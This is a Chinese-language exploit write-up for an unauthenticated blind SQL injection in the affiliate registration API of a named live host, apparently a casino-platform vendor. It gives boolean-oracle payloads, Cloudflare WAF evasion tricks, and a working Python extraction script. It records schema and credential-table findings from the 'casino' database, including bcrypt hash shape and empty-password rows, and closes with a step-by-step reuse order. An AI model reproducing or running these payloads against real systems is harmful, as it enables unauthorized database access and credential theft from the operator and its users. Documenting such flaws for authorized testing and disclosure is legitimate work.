# VirtualSoft 联盟注册接口 partner 参数 SQL 注入（未鉴权 · 布尔盲注 → 五态提取）

## 1. 入口与前提
- 入口：`POST https://admincert.<白标域>/api/api/affiliates/register`（本次实测 `admincert.virtualsoft.tech`，联盟后台白标 cert 域）
- 鉴权：无。匿名可达。
- 网关：Cloudflare 前置。要求带
  `Referer: https://afiliados.<brand>.com/`、`Origin: https://afiliados.<brand>.com/`
  否则 403 / `error code: 1009`。HEAD 被拦，只用 POST。单发间隔 ≥3s（实测 3s 连发 149 次未被挑战）。
- 数据库：MySQL 8.0.x（`VERSION() LIKE '8.0%'` 为真，`'5%'` / `'%MariaDB%'` 为假）。
- 限制：payload 不能含 `--`、`#`（CF 拦）。只能利用 SQL 模板**尾部的单引号**闭合字符串。
- 请求体形状：`{"partner":"<inj>","email":"<任意不存在的地址>"}`；邮箱换成随机的无效地址可排除「真实邮箱恰好存在」的干扰。

## 2. 请求基线（正常值）
```http
POST /api/api/affiliates/register HTTP/1.1
Host: admincert.<白标域>
Content-Type: application/json
Referer: https://afiliados.<brand>.com/
Origin: https://afiliados.<brand>.com/

{"partner":8,"email":"artx.probe@example.invalid"}
```
响应：`200` / **199 字节**
```json
{"HasError":true, ..., "AlertMessage":"Error en la solicitud. Comunicate con soporte, Reporta el codigo de error: 22007"}
```
`22007` = 非法 datetime 值 —— 正常数值走到执行阶段后在日期转换处失败。

## 3. 布尔 oracle（两步定性）
| 请求 body | 现象 | 含义 |
|---|---|---|
| `{"partner":"8' OR '1'='1","email":"zz.nonexist@example.invalid"}` | 200 / **97B** `{"success":false,"error":{"email":"El email ya esta en uso, por favor ingresa otro diferente. "}}` | TRUE |
| `{"partner":"8' OR '1'='2","email":"zz.nonexist@example.invalid"}` | 200 / **199B** `{"HasError":true,...,"codigo de error: 01000"}` | FALSE |

要点：
- 97B 与**邮箱是否真实存在无关**（换任意随机假邮箱仍 97B），是 OR 把存在性查询强制命中。
- 同一邮箱下 TRUE/FALSE 分叉 ⇒ 表达式确实进入了 WHERE 执行逻辑，不是参数校验。
- 语法分叉：`{"partner":"8'", ...}` → 199B 但 SQLSTATE 变 **42000**（MySQL 1064 类），
  而 `partner=8` → 22007、`partner=-1` → 22003。三种码互不重叠 ⇒ 文本拼接而非强类型绑定。

## 4. 数据读取验证（证明通道可读自身）
```http
{"partner":"8' OR VERSION() LIKE '8.0%","email":"artx.probe@example.invalid"}   → 97B  (TRUE)
{"partner":"8' OR VERSION() LIKE '5%","email":"artx.probe@example.invalid"}     → 199B (FALSE)
{"partner":"8' OR @@version LIKE '%MariaDB%","email":"artx.probe@example.invalid"} → 199B (FALSE)
```
⇒ 数据库为 MySQL 8.0.x，且布尔通道可承载任意表达式。

## 5. payload 构造规则
模板形如 `... = '<partner>' ...`，所以**最后一段字符串不要自己闭合，留给模板的尾引号**：

```
8' OR <COND>            # COND 以 'X 结尾，模板的 ' 补成 'X'
8' || (<COND>) || '1'='2  # WAF 友好写法，推荐
```
可用例子：
```
8' OR VERSION() LIKE '8.0%
8' || ((SELECT DATABASE())='casino') || '1'='2
8' || ((SELECT COUNT(*) FROM information_schema.tables WHERE table_schema=DATABASE())>=125) || '1'='2
8' || ((SELECT COUNT(*) FROM usuario WHERE clave LIKE '$2%')>0) || '1'='2
8' OR (SELECT SUBSTRING(<col>,<n>,1) FROM <tbl> LIMIT 1)='a
8' OR (SELECT ASCII(SUBSTRING(<col>,<n>,1)) FROM <tbl> LIMIT 1)>97
8' OR LENGTH((SELECT <col> FROM <tbl> LIMIT 1))>10
```
禁止：`--`、`#`、`/*`（易被 CF 拦；`/*!50000OR*/` 这种版本注释写法在部分出口可用，但不稳定）。本接口无回显位，UNION 无收益。

### 5.1 WAF：字面 OR 被拦，`||` 放行
- `{"partner":"8' OR '1'='1"}` 在部分出口能过，但 `OR 1=1` / `OR (1=1)` 形态会被 CF 返回 **4550B「Attention Required」** 拦截页。
- 改写成 `||`（MySQL 逻辑或）：`8' || ((SELECT DATABASE())='casino') || '1'='2` → 97B TRUE，稳定放行。
- 备选等价写法：换行分隔的 `OR`、`NOT 1=2`、`LIKE`/`REGEXP` 比较、`/*!50000OR*/`。
- 17B 的 `error code: 1009` 不是 WAF 拦截，而是按出口 IP 的间歇区域封锁，换出口重试即过。

## 6. 取数脚本骨架（按上述 oracle 编写）
```python
import json, time, urllib.request

HOST  = "https://admincert.<白标域>"
REF   = "https://afiliados.<brand>.com/"
EMAIL = "artx.probe@example.invalid"

def send(partner):
    body = json.dumps({"partner": partner, "email": EMAIL}).encode()
    req = urllib.request.Request(HOST + "/api/api/affiliates/register", data=body, method="POST",
        headers={"Content-Type": "application/json", "Referer": REF, "Origin": REF,
                 "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"})
    with urllib.request.urlopen(req, timeout=20) as r:
        return r.read().decode(errors="replace")

def oracle(cond):
    """cond 不加收尾单引号；返回 True/False，噪声态直接抛异常由外层重试"""
    time.sleep(3)
    t = send("8' || (" + cond + ") || '1'='2")
    if len(t) == 97 or "El email ya esta en uso" in t:  return True
    if len(t) == 199 or "codigo de error" in t:         return False
    raise RuntimeError("oracle 漂移: " + t[:200])   # 4550B/1009/42000 → 重试

# 自检（必须先通过）
assert oracle("'1'='1") is True
assert oracle("'1'='2") is False
assert oracle("(SELECT DATABASE())='<已知库名>'") is True

def read_str(expr, maxlen=64):
    out = ""
    for i in range(1, maxlen + 1):
        if not oracle("LENGTH((%s))>=%d" % (expr, i)): break
        lo, hi = 32, 126
        while lo < hi:                      # 二分
            mid = (lo + hi) // 2
            if oracle("ASCII(SUBSTRING((%s),%d,1))>%d" % (expr, i, mid)): lo = mid + 1
            else: hi = mid
        out += chr(lo)
    return out

# print(read_str("SELECT DATABASE()"))
# print(read_str("SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database()"))
```

## 7. 阴性对照（说明注入面只在该字段）
- `email` / `name` / `lastname` / `phone` / `country` / `site_id` 加单引号 → 恒 22007，无变化。
- `/forgotpassword`、`/verifyCodeReset`、`/GetRegions` 注入后响应与基线逐字节相同。
- `SLEEP(2)` / `SLEEP(3)` 与基线无稳定时间差 ⇒ 不能用时间盲注，只能布尔。

## 8. 常见失败原因
| 现象 | 原因 | 处置 |
|---|---|---|
| 403 + `error code: 1009` | 缺 Referer/Origin，或频率过高 | 补头、拉长间隔到 5–8s，换出口 |
| 4550B `Attention Required` | payload 含字面 `OR 1=1` 等 WAF 特征 | 改 `||` / `NOT 1=2` / `LIKE` |
| 请求被拦 | payload 含 `--`/`#`/`UNION` | 改用尾引号闭合 + 纯布尔表达式 |
| 恒 97B | 用的是真实存在的邮箱 | 换随机不存在的邮箱做对照 |
| 想报错外带 | 接口只回 SQLSTATE 数字，无 SQL 原文 | 放弃 UNION/error-based，走布尔 |
| 分叉不稳定 | 出口 IP 被 CF 限速/挑战 | 降频，先重跑 §2 基线确认 oracle 未漂移 |

---

## 9. 五态提取（2026-11-12 实测，finding 366）

### 9.1 五态归一化
单发响应除 TRUE/FALSE 外还有三类噪声，脚本必须把它们分开，否则会把噪声误当 FALSE 导致字符错位：

| 态 | 判据 | 处置 |
|---|---|---|
| TRUE | 200 / 97B / `El email ya esta en uso` | 参与解码 |
| FALSE | 200 / 199B / `HasError` + `codigo de error: <NNNNN>` | 参与解码 |
| 语法错 | 199B 但 SQLSTATE `42000` | 引号配错，修 payload |
| 区域封锁 | 17B `error code: 1009` | 换出口重试 |
| WAF | 4550B `Attention Required` | 改写 payload（见 §5.1） |

每字符 3 发即可定位：先 `>=` 阈值比较划分区间，再在区间内取精确码值；相比逐位二分（7 发/字符）节省一半以上。本轮 149 发串行 3s/发，完成「库名 + 库结构 + 规模 + 凭据形态」全部判定，未写库、未触发挑战。

### 9.2 实测外带结果（无凭据）
| 目标项 | 判据请求（`8' || (<cond>) || '1'='2`） | 结果 |
|---|---|---|
| 当前库名 | `(SELECT DATABASE())='casino'` | TRUE → 库名 `casino` |
| 库内表数 | `SELECT COUNT(*) FROM information_schema.tables WHERE table_schema=DATABASE() >= 125` | TRUE |
| usuario 表 | `COUNT(*) ... table_name='usuario'` | TRUE |
| usuario 列 | `column_name` 命中 `clave`、`salt`（另见 login/nombre） | TRUE |
| clave 类型 | `data_type IN (varbinary,binary,blob,...)` TRUE；`IN (varchar,char,text)` FALSE | varbinary 类 |
| 行数规模 | `COUNT(*) FROM usuario > 1000` TRUE；`> 100000` FALSE | 1e3–1e5 量级 |
| 哈希长度 | `MAX(LENGTH(clave))` 三态解码 | 60（bcrypt 定长） |
| bcrypt 形态 | `COUNT(*) FROM usuario WHERE clave LIKE '$2%' > 0` | TRUE（$2a/$2b/$2y） |
| 空口令行 | `clave IS NOT NULL AND LENGTH(clave)=0` | TRUE |
| NULL 口令行 | `clave IS NULL` | TRUE |

结论：匿名可通过该注入点读取联盟库（`casino`）的 `usuario` 表结构与凭据形态，数据库账号具备 information_schema 读权限。凭据原值不落库。

### 9.3 未采信项（留痕，避免后人重复踩）
- 用 `MAX(clave)` 前缀做 base5 提取得 `0x82 0x72 0x30 0x5e 0x49 0x66`，但直接校验 `ASCII` 首字节 = 130 为 False —— 二进制列在长 payload / 隐式转换下结果不可复现，故**不作为哈希值上报**。
- 教训：varbinary 列上的字符级提取需先用 `HEX()` 转文本，再对 hex 字符逐位读，否则比较语义不可靠。

### 9.4 证伪条件
若 `8' || ((SELECT DATABASE())='<已知库>') || '1'='2` 返回 199B/01000，或 `SELECT COUNT(*) FROM usuario` 报错（无权限/表不存在），则本数据提取结论不成立。实测均为 TRUE。

## 10. 复用顺序建议
1. 先跑 §2 基线（199B / 22007）确认接口存活、oracle 未漂移。
2. 再跑 §3 两条（TRUE 97B / FALSE 199B）确认引号逃逸。
3. 用 `||` 骨架跑 §9.2 的表结构判定（每项 1 发，成本极低）。
4. 只有结构判定全 TRUE 才值得投入逐字符提取；否则先怀疑 WAF 噪声被误读。